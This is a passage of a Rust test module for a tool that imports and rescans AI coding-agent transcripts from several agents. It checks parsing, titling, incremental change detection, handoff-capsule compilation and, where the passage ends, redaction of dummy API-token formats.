            std::fs::create_dir_all(proj.join(&id).join("subagents")).unwrap();
            std::fs::write(
                &main,
                format!(
                    "{{\"type\":\"user\",\"uuid\":\"u{i}\",\"sessionId\":\"{id}\",\"message\":{{\"role\":\"user\",\"content\":\"prompt {i}\"}}}}\n"
                ),
            )
            .unwrap();
            set_mtime(&main, 1_700_000_000 + i * 100);
            // Sub-agent file, newer than every main file: used to eat the 50-file quota.
            let sub = proj
                .join(&id)
                .join("subagents")
                .join(format!("agent-{i}.jsonl"));
            std::fs::write(
                &sub,
                "{\"type\":\"user\",\"isSidechain\":true,\"message\":{\"content\":\"sub\"}}\n",
            )
            .unwrap();
            set_mtime(&sub, 1_800_000_000 + i);
        }
        let (sessions, report) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            20,
        );
        assert_eq!(sessions.len(), 20);
        assert_eq!(report.skipped_subagent_files, 60);
        assert_eq!(report.truncated_by_limit, 40);
        let mut prompts: Vec<String> = sessions
            .iter()
            .map(|s| s.turns[0].content.clone())
            .collect();
        prompts.sort();
        let mut expected: Vec<String> = (40..60).map(|i| format!("prompt {i}")).collect();
        expected.sort();
        assert_eq!(prompts, expected, "the 20 most recent sessions");
        // Unlimited: everything.
        let (all, rep) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            1000,
        );
        assert_eq!(all.len(), 60);
        assert_eq!(rep.truncated_by_limit, 0);
        let _ = std::fs::remove_dir_all(&root);
    }

    fn claude_line(uuid: &str, text: &str) -> String {
        format!(
            "{{\"type\":\"user\",\"uuid\":\"{uuid}\",\"message\":{{\"content\":\"{text}\"}}}}\n"
        )
    }

    fn append(path: &Path, text: &str) {
        use std::io::Write;
        let mut f = std::fs::OpenOptions::new().append(true).open(path).unwrap();
        f.write_all(text.as_bytes()).unwrap();
    }

    #[test]
    fn a_repeated_scan_opens_only_transcripts_that_changed() {
        let root = tmp_dir("incremental");
        let proj = root.join("-w-app");
        std::fs::create_dir_all(&proj).unwrap();
        let a = proj.join("aaaaaaaa-0000-4000-8000-000000000001.jsonl");
        let b = proj.join("bbbbbbbb-0000-4000-8000-000000000002.jsonl");
        let empty = proj.join("cccccccc-0000-4000-8000-000000000003.jsonl");
        std::fs::write(&a, claude_line("u1", "first") + "not json\n").unwrap();
        std::fs::write(&b, claude_line("u2", "other")).unwrap();
        std::fs::write(&empty, "{\"type\":\"summary\"}\n").unwrap();
        for (file, at) in [(&a, 3_000), (&b, 2_000), (&empty, 1_000)] {
            set_mtime(file, at);
        }
        let scan = || scan_transcript_directory(&root, ExternalAgentSource::ClaudeCode, 100, true);

        let (first, report) = scan();
        assert!(first.iter().all(|f| !f.is_unread()));
        assert_eq!((report.scanned_files, report.bad_lines), (3, 1));
        assert_eq!(report.unreadable_or_empty_files, 1);

        // Same size and time, other text: only someone who opens the file could notice.
        std::fs::write(&b, claude_line("u2", "OTHER")).unwrap();
        set_mtime(&b, 2_000);
        let (second, again) = scan();
        assert_eq!(
            again, report,
            "an unchanged folder reports the same numbers"
        );
        assert!(second.iter().all(|f| f.is_unread() && f.turns.is_empty()));
        for (old, new) in first.iter().zip(&second) {
            assert_eq!(old.external_session_id, new.external_session_id);
            assert_eq!((&old.title, &old.folder), (&new.title, &new.folder));
        }

        append(&a, &claude_line("u3", "second"));
        std::fs::create_dir_all(b.with_extension("").join("subagents")).unwrap();
        let (third, _) = scan();
        assert!(!third[0].is_unread());
        assert_eq!(third[0].turns.len(), 2);
        assert!(third[1].is_unread(), "b did not change");
        std::fs::write(b.with_extension("").join("subagents/agent-1.jsonl"), "{}\n").unwrap();
        let (fourth, _) = scan();
        assert!(fourth[0].is_unread());
        assert_eq!(fourth[1].subagent_count, 1, "a new sub-agent counts too");
        // The scan a person points at a folder always reads.
        let (plain, _) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            9,
        );
        assert!(plain.iter().all(|s| !s.turns.is_empty()));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_session_is_skipped_only_after_that_version_was_stored() {
        let root = tmp_dir("receipt");
        let file = root.join("rollout-1.jsonl");
        std::fs::write(&file, "{\"role\":\"user\",\"content\":\"one\"}\n").unwrap();
        let scan = || {
            let (mut found, _) =
                scan_transcript_directory(&root, ExternalAgentSource::CodexCli, 9, true);
            found.remove(0)
        };
        drop(scan());
        // Read before, but never stored (its provider was off): the messages can still be had.
        let found = scan();
        assert!(found.is_unread());
        assert_eq!(found.stored_mark(), None);
        let (session, receipt) = found.into_session().unwrap();
        assert_eq!(session.turns[0].content, "one");
        assert!(session.turns[0].timestamp.is_some());

        receipt.unwrap().stored(Some(7));
        assert_eq!(scan().stored_mark(), Some(7));
        // A new title or directory from the Codex database has to be stored as well.
        let mut retitled = scan();
        retitled.title = "From the database".into();
        assert_eq!(retitled.stored_mark(), None);

        // The file grew after it was read: storing the old version must not hide the new line.
        append(&file, "{\"role\":\"assistant\",\"content\":\"two\"}\n");
        let (_, late) = scan().into_session().unwrap();
        append(&file, "{\"role\":\"user\",\"content\":\"three\"}\n");
        assert!(!scan().is_unread());
        late.unwrap().stored(Some(8));
        assert_eq!(scan().stored_mark(), None);
        assert_eq!(scan().into_session().unwrap().0.turns.len(), 3);

        // Gone between the scan and the import: nothing to store.
        let found = scan();
        std::fs::remove_file(&file).unwrap();
        assert!(found.into_session().is_none());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn forgetting_transcripts_is_limited_to_the_given_agents() {
        let root = tmp_dir("forget");
        std::fs::write(
            root.join("a.jsonl"),
            "{\"role\":\"user\",\"content\":\"hi\"}\n",
        )
        .unwrap();
        let unread = || {
            let (found, _) =
                scan_transcript_directory(&root, ExternalAgentSource::Antigravity, 9, true);
            found[0].is_unread()
        };
        assert!(!unread());
        forget_known_transcripts(Some(&["ollama_app"]));
        assert!(unread());
        forget_known_transcripts(Some(&["antigravity"]));
        assert!(!unread());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn codex_database_titles_reach_sessions_that_were_not_read_again() {
        let base = tmp_dir("codex-db");
        let sessions = base.join("sessions");
        std::fs::create_dir_all(&sessions).unwrap();
        let line = |id: &str, text: &str| {
            format!(
                "{{\"type\":\"session_meta\",\"payload\":{{\"id\":\"{id}\"}}}}\n\
                 {{\"role\":\"user\",\"content\":\"{text}\"}}\n"
            )
        };
        std::fs::write(sessions.join("r1.jsonl"), line("t1", "hello")).unwrap();
        // Known only from the database, outside the scanned folder.
        let moved = base.join("moved.jsonl");
        std::fs::write(&moved, line("t2", "moved")).unwrap();
        let db = rusqlite::Connection::open(base.join("state_5.sqlite")).unwrap();
        db.execute_batch(
            "CREATE TABLE threads (id TEXT, title TEXT, cwd TEXT, rollout_path TEXT);
             INSERT INTO threads VALUES ('t1', 'First', '/w/app', NULL);",
        )
        .unwrap();
        db.execute(
            "INSERT INTO threads VALUES ('t2', NULL, NULL, ?1)",
            [moved.to_string_lossy()],
        )
        .unwrap();
        let scan = || {
            let (mut found, mut report) =
                scan_transcript_directory(&sessions, ExternalAgentSource::CodexCli, 9, true);
            discover_codex_sqlite_and_history_fallback(&base, &mut found, &mut report, true);
            (found, report)
        };
        let (first, report) = scan();
        assert_eq!(first.len(), 2);
        for f in first {
            let (_, receipt) = f.into_session().unwrap();
            receipt.unwrap().stored(Some(1));
        }
        let (second, again) = scan();
        assert_eq!(again, report);
        for f in &second {
            assert!(f.is_unread());
            assert_eq!(f.stored_mark(), Some(1));
        }
        assert_eq!(second[0].title, "First");
        assert_eq!(second[0].folder, "app");

        db.execute("UPDATE threads SET title = 'Renamed' WHERE id = 't1'", [])
            .unwrap();
        let (mut third, _) = scan();
        let renamed = third.remove(0);
        assert_eq!(renamed.stored_mark(), None);
        let (session, _) = renamed.into_session().unwrap();
        assert_eq!(session.title, "Renamed");
        assert_eq!(session.working_dir.as_deref(), Some("/w/app"));
        assert_eq!(session.turns.len(), 1);
        drop(db);
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn claude_desktop_transcripts_are_read_again_only_when_they_or_their_manifest_change() {
        let root = tmp_dir("desk-incremental");
        let tab = root.join("claude-code-sessions/org");
        let code = tab.join("local_s1/.claude/projects/p");
        let cowork = tab.join("local_s2");
        std::fs::create_dir_all(&code).unwrap();
        std::fs::create_dir_all(&cowork).unwrap();
        let manifest = |id: &str, title: &str| {
            std::fs::write(
                tab.join(format!("local_{id}.json")),
                format!(
                    "{{\"sessionId\":\"local_{id}\",\"title\":\"{title}\",\"cwd\":\"/w/{id}\"}}"
                ),
            )
            .unwrap();
        };
        manifest("s1", "Code");
        manifest("s2", "Work");
        std::fs::write(code.join("x1.jsonl"), claude_line("u1", "hello")).unwrap();
        std::fs::write(
            cowork.join("audit.jsonl"),
            "{\"role\":\"user\",\"content\":\"please\"}\n",
        )
        .unwrap();
        let scan = || {
            let (mut found, report) = scan_claude_desktop(&root, 9, true);
            found.sort_by(|a, b| a.title.cmp(&b.title));
            (found, report)
        };
        let (first, report) = scan();
        assert_eq!(first.len(), 2);
        assert!(first.iter().all(|f| !f.is_unread()));
        let (second, again) = scan();
        assert_eq!(again, report);
        for (old, new) in first.iter().zip(second) {
            assert!(new.is_unread());
            let (session, _) = new.into_session().unwrap();
            assert_eq!(session.source, ExternalAgentSource::ClaudeApp);
            assert_eq!(session.external_session_id, old.external_session_id);
            assert_eq!((&session.title, &session.folder), (&old.title, &old.folder));
            assert_eq!(session.turns.len(), old.turns.len());
            assert_eq!(session.turns[0].content, old.turns[0].content);
            assert_eq!(session.turns[0].timestamp, old.turns[0].timestamp);
        }
        manifest("s2", "Work renamed");
        let (third, _) = scan();
        assert!(third[0].is_unread());
        assert!(!third[1].is_unread());
        assert_eq!(third[1].title, "Work renamed");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn injected_events_are_plumbing_but_real_prompts_are_not() {
        for injected in [
            "<task-notification>\n<task-id>b1</task-id>\n</task-notification>",
            "  <ci-monitor-event>checks failed</ci-monitor-event>",
            "<side-sessions-event>done</side-sessions-event>",
        ] {
            assert!(is_claude_plumbing(injected), "{injected}");
        }
        assert!(!is_claude_plumbing(
            "Fix the failing task-notification test"
        ));
        assert!(!is_claude_plumbing("Windowstada çalışabiliyor musun"));
    }

    // R2: meta rows, sidechain, slash-command plumbing, compaction summary, a response split over
    // rows with one message.id, thinking blocks and a truncated last line.
    #[test]
    fn claude_code_skips_meta_sidechain_and_merges_message_id() {
        let jsonl = [
            r#"{"type":"summary","summary":"Old summary","leafUuid":"x"}"#,
            r#"{"type":"user","uuid":"u0","parentUuid":null,"sessionId":"s-r2","cwd":"/home/u/app","isMeta":true,"message":{"role":"user","content":"Caveat: The messages below were generated by the user while running local commands. DO NOT respond."}}"#,
            r#"{"type":"user","uuid":"u0b","parentUuid":"u0","sessionId":"s-r2","message":{"role":"user","content":"<command-name>/clear</command-name>"}}"#,
            r#"{"type":"user","uuid":"u1","parentUuid":"u0b","sessionId":"s-r2","timestamp":"2026-05-01T10:00:00.000Z","message":{"role":"user","content":"Fix the login bug"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","sessionId":"s-r2","timestamp":"2026-05-01T10:00:02.000Z","message":{"id":"msg_1","role":"assistant","model":"claude-x","content":[{"type":"thinking","thinking":"hmm"}]}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"a1","sessionId":"s-r2","message":{"id":"msg_1","role":"assistant","content":[{"type":"text","text":"Looking at auth.rs"}]}}"#,
            r#"{"type":"assistant","uuid":"a3","parentUuid":"a2","sessionId":"s-r2","message":{"id":"msg_1","role":"assistant","content":[{"type":"tool_use","name":"Read","input":{"file_path":"src/auth.rs"}}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a3","sessionId":"s-r2","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t","content":"fn login(){}"}]}}"#,
            r#"{"type":"assistant","uuid":"sc1","parentUuid":"u2","isSidechain":true,"sessionId":"s-r2","message":{"id":"msg_sc","role":"assistant","content":[{"type":"text","text":"SIDECHAIN subagent chatter"}]}}"#,
            r#"{"type":"user","uuid":"cs","parentUuid":"u2","isCompactSummary":true,"sessionId":"s-r2","message":{"role":"user","content":"This session is being continued from a previous conversation..."}}"#,
            r#"{"type":"assistant","uuid":"a4","parentUuid":"u2","sessionId":"s-r2","message":{"id":"msg_2","role":"assistant","content":[{"type":"text","text":"Fixed."}]}}"#,
            r#"{"type":"ai-title","aiTitle":"Fix login bug","sessionId":"s-r2"}"#,
            r#"{"type":"user","uuid":"u3","parentUuid":"a4","sessionId":"s-r2","message":{"role":"user","content":"trunc"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("s-r2.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        let shown: Vec<(String, String)> = s
            .turns
            .iter()
            .map(|t| (t.role.clone(), t.content.clone()))
            .collect();
        assert_eq!(
            shown,
            vec![
                ("user".to_string(), "Fix the login bug".to_string()),
                ("assistant".to_string(), "Looking at auth.rs".to_string()),
                ("assistant".to_string(), "Fixed.".to_string()),
            ]
        );
        assert_eq!(s.turns[1].tool_actions, vec!["Read".to_string()]);
        assert_eq!(s.turns[1].key.as_deref(), Some("cc:msg_1"));
        assert_eq!(s.title, "Fix login bug", "ai-title beats the first prompt");
        assert_eq!(s.bad_lines, 1);
        assert_eq!(s.working_dir.as_deref(), Some("/home/u/app"));
        assert_eq!(s.touched_files, vec!["src/auth.rs".to_string()]);
    }

    #[test]
    fn claude_code_title_falls_back_to_first_real_prompt_not_plumbing() {
        let jsonl = [
            r#"{"type":"user","uuid":"u0","isMeta":true,"message":{"content":"Caveat: The messages below were generated by the user while running local commands."}}"#,
            r#"{"type":"user","uuid":"u1","message":{"content":"Add rate limiting"}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("x.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        assert_eq!(s.title, "Add rate limiting");
        assert_eq!(s.turns.len(), 1);
    }

    #[test]
    fn titles_skip_wrappers_and_mirk_replayed_context() {
        assert_eq!(
            title_from_text("  Fix the login bug\nmore"),
            "Fix the login bug"
        );
        assert_eq!(
            title_from_text("<session_context>\ncwd: C:/x\n</session_context>\n\nAdd dark mode"),
            "Add dark mode"
        );
        assert_eq!(
            title_from_text(
                "<pasted_content id=\"10f2\">\nRelease notes v2\nline\n</pasted_content>"
            ),
            "Release notes v2"
        );
        assert_eq!(
            title_from_text(
                "Below are the previous conversation turns in this project. Without repeating earlier steps, directly fulfil the latest user request:\n\n[User]: hi\n\n[Agent]: hello\n\n[New request]: Write the README"
            ),
            "Write the README"
        );
        assert_eq!(
            title_from_text(
                "Background (from the session that started this one):\n\nPort the router fix"
            ),
            "Port the router fix"
        );
        // Ordinary text that happens to start with a tag is kept.
        assert_eq!(
            title_from_text("<div> is not centred"),
            "<div> is not centred"
        );
    }

    #[test]
    fn claude_code_follows_parent_uuid_active_branch() {
        // u1 -> a1 -> u2(old prompt) -> a2(old answer); the user rewound and edited: u1 -> a1 -> u2b -> a2b
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"first"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"answer one"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a1","message":{"content":"old second prompt"}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"u2","message":{"id":"m2","content":[{"type":"text","text":"old answer"}]}}"#,
            r#"{"type":"user","uuid":"u2b","parentUuid":"a1","message":{"content":"edited second prompt"}}"#,
            r#"{"type":"assistant","uuid":"a2b","parentUuid":"u2b","message":{"id":"m3","content":[{"type":"text","text":"new answer"}]}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("b.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        let texts: Vec<&str> = s.turns.iter().map(|t| t.content.as_str()).collect();
        assert_eq!(
            texts,
            ["first", "answer one", "edited second prompt", "new answer"]
        );
    }

    #[test]
    fn claude_code_keeps_history_before_a_compaction_break() {
        // The first row after a compaction has parentUuid null: older rows are disconnected from
        // the active chain and must stay.
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"before compaction"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"ok"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":null,"message":{"content":"after compaction"}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("c.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        assert_eq!(s.turns.len(), 3);
    }

    // R4: the file name (a UUID) is the session id even if rows inside carry another sessionId.
    #[test]
    fn claude_code_session_id_comes_from_uuid_file_name() {
        let root = tmp_dir("r4");
        let proj = root.join("-home-u-app");
        std::fs::create_dir_all(&proj).unwrap();
        let id = "11111111-2222-4333-8444-555555555555";
        let f = proj.join(format!("{id}.jsonl"));
        std::fs::write(
            &f,
            r#"{"type":"user","uuid":"u1","sessionId":"99999999-2222-4333-8444-555555555555","message":{"content":"hi"}}"#,
        )
        .unwrap();
        let s = parse_claude_code_jsonl_file(&f).unwrap().unwrap();
        assert_eq!(s.external_session_id, id);
        assert_eq!(
            s.resume_cmd.as_deref(),
            Some(format!("claude --resume {id}").as_str())
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    // R5: legacy Codex rollouts of the same day must not collapse into one thread id, and the
    // user_instructions preamble must not become the title.
    #[test]
    fn codex_filters_user_instructions_and_legacy_uses_first_line_id() {
        let new_fmt = [
            r#"{"timestamp":"2026-05-07T10:00:00Z","type":"session_meta","payload":{"id":"cdx-new-1","cwd":"/w/proj"}}"#,
            r#"{"timestamp":"2026-05-07T10:00:01Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"<user_instructions>\nAGENTS.md contents</user_instructions>"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:02Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"<environment_context>cwd</environment_context>"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:03Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"Refactor the parser"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:09Z","type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"Done."}]}}"#,
        ]
        .join("\n");
        let s = parse_generic_agent_jsonl_str(
            Path::new("rollout-2026-05-07T10-00-00-x.jsonl"),
            &new_fmt,
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_eq!(s.title, "Refactor the parser");
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.external_session_id, "cdx-new-1");

        let legacy = |id: &str| {
            [
                format!(r#"{{"id":"{id}","timestamp":"2025-05-07T10:00:00.000Z","instructions":null}}"#),
                r#"{"type":"message","role":"user","content":[{"type":"input_text","text":"hello legacy"}]}"#.to_string(),
            ]
            .join("\n")
        };
        let a = parse_generic_agent_jsonl_str(
            Path::new("rollout-2025-05-07T10-11-22-aaaa.jsonl"),
            &legacy("legacy-a"),
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        let b = parse_generic_agent_jsonl_str(
            Path::new("rollout-2025-05-07T17-33-44-bbbb.jsonl"),
            &legacy("legacy-b"),
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_ne!(a.external_session_id, b.external_session_id);
        assert_ne!(a.stable_thread_id(), b.stable_thread_id());
        // No per-line time in old rollouts: the session start is used.
        assert_eq!(
            a.turns[0].timestamp.as_deref(),
            Some("2025-05-07T10:00:00.000Z")
        );
    }

    #[test]
    fn thread_ids_do_not_collide_on_long_common_prefixes() {
        let mk = |id: &str| ImportedAgentSession {
            source: ExternalAgentSource::CodexCli,
            external_session_id: id.to_string(),
            folder: "f".into(),
            working_dir: None,
            title: "t".into(),
            resume_cmd: None,
            subagent_count: 0,
            touched_files: vec![],
            turns: vec![],
            transcript_path: String::new(),
            bad_lines: 0,
        };
        let a = mk("rollout-2025-05-07T10-11-22-aaaa");
        let b = mk("rollout-2025-05-07T17-33-44-bbbb");
        assert_ne!(a.stable_thread_id(), b.stable_thread_id());
        assert_eq!(a.stable_thread_id(), a.stable_thread_id());
    }

    #[test]
    fn mirk_context_prompt_runs_are_not_imported_as_codex_sessions() {
        let jsonl = format!(
            "{}\n{}",
            r#"{"type":"session_meta","payload":{"id":"mirk-run-1"}}"#,
            serde_json::json!({"type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text": format!("{MIRK_CONTEXT_PROMPT_MARKER}\n\n[user]: hi")}]}})
        );
        assert!(parse_generic_agent_jsonl_str(
            Path::new("r.jsonl"),
            &jsonl,
            ExternalAgentSource::CodexCli,
            "codex-workspace"
        )
        .unwrap()
        .is_none());
    }

    // R6: several chats in one file, pretty-printed JSON, block content, roles.
    #[test]
    fn raw_payload_imports_all_conversations_and_pretty_json() {
        let arr = r#"[
          {"id":"c1","title":"One","messages":[{"role":"user","content":"q1"},{"role":"system","content":"sys"},{"role":"assistant","content":[{"type":"text","text":"a1"}]}]},
          {"id":"c2","title":"Two","messages":[{"role":"user","content":"q2"}]},
          {"id":"c3","title":"Three","messages":[{"role":"tool","content":"x"},{"role":"user","content":"q3"}]}
        ]"#;
        let all = parse_raw_transcript_payload_all(
            "chats.json",
            arr,
            None,
            Some(ExternalAgentSource::ClaudeApp),
        );
        assert_eq!(all.len(), 3);
        assert_eq!(
            all[0].turns.len(),
            2,
            "system row dropped, block content kept"
        );
        assert_eq!(all[0].turns[1].content, "a1");
        assert_eq!(all[2].turns.len(), 1, "tool row dropped");
        let ids: BTreeSet<&str> = all.iter().map(|s| s.external_session_id.as_str()).collect();
        assert_eq!(ids.len(), 3);

        let pretty = "{\n  \"title\": \"P\",\n  \"messages\": [\n    {\"role\": \"user\", \"content\": \"hello\"}\n  ]\n}";
        let one = parse_raw_transcript_payload_all("pretty.json", pretty, None, None);
        assert_eq!(one.len(), 1);
        assert_eq!(one[0].title, "P");

        // Same id across uploads of a grown chat: the stable native id is kept.
        let a = parse_raw_transcript_payload_all("conversations-2026-11.json", arr, None, None);
        let b = parse_raw_transcript_payload_all("conversations-2026-12.json", arr, None, None);
        assert_eq!(a[0].external_session_id, b[0].external_session_id);
    }

    #[test]
    fn raw_payload_without_native_ids_gets_distinct_ids() {
        let mk = |q: &str| format!(r#"[{{"messages":[{{"role":"user","content":"{q}"}}]}}]"#);
        let a = parse_raw_transcript_payload_all("conversations-.json", &mk("alpha"), None, None);
        let b = parse_raw_transcript_payload_all("conversations-.json", &mk("beta"), None, None);
        assert_ne!(a[0].external_session_id, b[0].external_session_id);
        assert_ne!(a[0].stable_thread_id(), b[0].stable_thread_id());
    }

    #[test]
    fn missing_keys_are_content_derived_and_stable() {
        let mut s = parse_raw_transcript_payload_all(
            "x.json",
            r#"{"messages":[{"role":"user","content":"same"},{"role":"user","content":"same"}]}"#,
            None,
            None,
        )
        .remove(0);
        s.assign_missing_keys();
        let k0 = s.turns[0].key.clone().unwrap();
        let k1 = s.turns[1].key.clone().unwrap();
        assert_ne!(k0, k1, "identical turns get distinct keys");
        let mut again = s.clone();
        again.turns.iter_mut().for_each(|t| t.key = None);
        again.assign_missing_keys();
        assert_eq!(again.turns[0].key.as_deref(), Some(k0.as_str()));
    }

    #[test]
    fn gemini_tool_only_messages_fold_into_the_answer() {
        let dir = tmp_dir("gem");
        let f = dir.join("session-1.json");
        std::fs::write(
            &f,
            r#"{"sessionId":"g-1","startTime":"2026-02-01T00:00:00Z","messages":[
                {"id":"m1","type":"user","content":"list files","timestamp":"2026-02-01T00:00:01Z"},
                {"id":"m2","type":"gemini","content":"","toolCalls":[{"name":"ls"}]},
                {"id":"m3","type":"gemini","content":"Here they are","timestamp":"2026-02-01T00:00:05Z"}]}"#,
        )
        .unwrap();
        let s = parse_gemini_cli_json_file(&f).unwrap();
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.turns[1].tool_actions, vec!["ls".to_string()]);
        assert_eq!(s.turns[1].key.as_deref(), Some("gm:m3"));
        assert_eq!(
            s.turns[1].timestamp.as_deref(),
            Some("2026-02-01T00:00:05Z")
        );
        assert_eq!(s.folder, "Gemini CLI");
        let _ = std::fs::remove_dir_all(&dir);
    }

    // R9 (shape only; real Cursor files not available): chat tabs yield both roles.
    #[test]
    fn ide_chatdata_tabs_import_assistant_bubbles() {
        let dir = tmp_dir("ide");
        let ws = dir.join("abcdef0123456789");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::write(
            ws.join("workspace.json"),
            r#"{"folder":"file:///home/u/my%20proj"}"#,
        )
        .unwrap();
        let db = ws.join("state.vscdb");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute(
                "CREATE TABLE ItemTable (key TEXT UNIQUE ON CONFLICT REPLACE, value BLOB)",
                [],
            )
            .unwrap();
            let chat = serde_json::json!({"tabs":[{"tabId":"t-1","chatTitle":"Refactor","bubbles":[
                {"type":"user","text":"question"},{"type":"ai","rawText":"answer"}]}]});
            conn.execute(
                "INSERT INTO ItemTable VALUES ('workbench.panel.aichat.view.aichat.chatdata', ?1)",
                [chat.to_string()],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO ItemTable VALUES ('aiService.prompts', ?1)",
                [r#"[{"text":"p1"},{"text":"p2"}]"#],
            )
            .unwrap();
        }
        let sessions = parse_ide_vscdb_sessions(&db, ExternalAgentSource::CursorIde);
        assert_eq!(sessions.len(), 2);
        let chat = sessions.iter().find(|s| s.title == "Refactor").unwrap();
        let roles: Vec<&str> = chat.turns.iter().map(|t| t.role.as_str()).collect();
        assert_eq!(roles, ["user", "assistant"]);
        assert_eq!(chat.working_dir.as_deref(), Some("/home/u/my proj"));
        let prompts = sessions.iter().find(|s| s.title == "p1").unwrap();
        assert_eq!(prompts.turns.len(), 2, "no 16-prompt cap, no key shadowing");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn timestamps_normalise_to_utc_rfc3339() {
        assert_eq!(
            normalize_timestamp("2026-05-01T12:00:00.000+02:00").as_deref(),
            Some("2026-05-01T10:00:00+00:00")
        );
        assert!(normalize_timestamp("yesterday").is_none());
    }

    #[test]
    fn compiles_compact_cross_agent_handoff_capsule() {
        let long_discussion = "Mimari analiz ve veritabanı indeks optimizasyonu ".repeat(40);
        let turns = vec![
            (
                "user".to_string(),
                "Antigravity ile başladığımız WebSocket köprüsünü tamamla".to_string(),
            ),
            ("assistant".to_string(), long_discussion),
        ];
        let capsule = compile_handoff_capsule(
            "Antigravity",
            "GPT-6.2 Sol",
            "High",
            &turns,
            &["crates/mirk-bridge/src/tunnel.rs".to_string()],
        );
        assert!(capsule.capsule_tokens < capsule.raw_transcript_tokens);
        assert!(capsule.saved_tokens_pct > 50.0);
        assert!(capsule.system_handoff_prompt.contains("Antigravity"));
        assert!(capsule.system_handoff_prompt.contains("GPT-6.2 Sol"));
    }

    #[test]
    fn handoff_bounds_large_history_and_preserves_the_final_correction() {
        let mut turns = vec![("user".into(), "İlk görev".into())];
        for n in 0..100 {
            turns.push(("assistant".into(), format!("{n}: {}", "ö".repeat(500))));
        }
        turns.push((
            "user".into(),
            format!("Düzeltme: {} — son istek Türkçe.", "界".repeat(5000)),
        ));
        let files: Vec<String> = (0..250)
            .map(|i| format!("src/{i}/modül_örneği.rs"))
            .collect();
        let capsule = compile_handoff_capsule("Claude", "Gemini", "High", &turns, &files);
        assert!(capsule.objective.starts_with("Düzeltme:"));
        assert!(capsule.objective.ends_with("son istek Türkçe."));
        assert!(capsule.system_handoff_prompt.contains("İlk görev"));
        assert!(capsule
            .system_handoff_prompt
            .contains("additional paths omitted"));
        assert!(capsule.system_handoff_prompt.chars().count() < 12_000);
        for path in capsule.touched_files {
            assert!(files.contains(&path));
            assert!(capsule.system_handoff_prompt.contains(&path));
        }
    }

    #[test]
    fn reads_cursor_vscdb_readonly_and_parses_web_export_json() {
        let tmp = std::env::temp_dir().join(format!("mirk-cursor-test-{}", std::process::id()));
        std::fs::create_dir_all(&tmp).unwrap();
        let db_path = tmp.join("state.vscdb");

        {
            let conn = rusqlite::Connection::open(&db_path).unwrap();
            conn.execute(
                "CREATE TABLE ItemTable (key TEXT PRIMARY KEY, value TEXT)",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO ItemTable (key, value) VALUES ('aiService.prompts', ?1)",
                [r#"[{"text":"Cursor içinde auth middleware refactor et"}]"#],
            )
            .unwrap();
        }

        let cur = parse_cursor_vscdb_readonly(&db_path).expect("Expected Cursor session");
        assert_eq!(cur.source, ExternalAgentSource::CursorIde);
        assert!(cur.turns[0].content.contains("auth middleware"));

        let web_json = r#"[{"name":"Web Export","chat_messages":[{"sender":"human","text":"API şemasını incele"},{"sender":"assistant","text":"Şema doğrulandı."}]}]"#;
        let imp = parse_raw_transcript_payload(
            "claude-export.json",
            web_json,
            Some("devsly-platform"),
            None,
        )
        .expect("Expected parsed JSON export");
        assert_eq!(imp.folder, "devsly-platform");
        assert_eq!(imp.turns.len(), 2);

        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn redacts_well_known_token_formats() {
        let samples = [
            "sk-ant-api03-AbCdEf0123456789xyz",
            "sk-proj-Ab12Cd34Ef56Gh78Ij90",
            "ghp_0123456789abcdefABCDEF0123456789abcd",
            "github_pat_11ABCDEFG0123456789_abcdefghijklmnop",
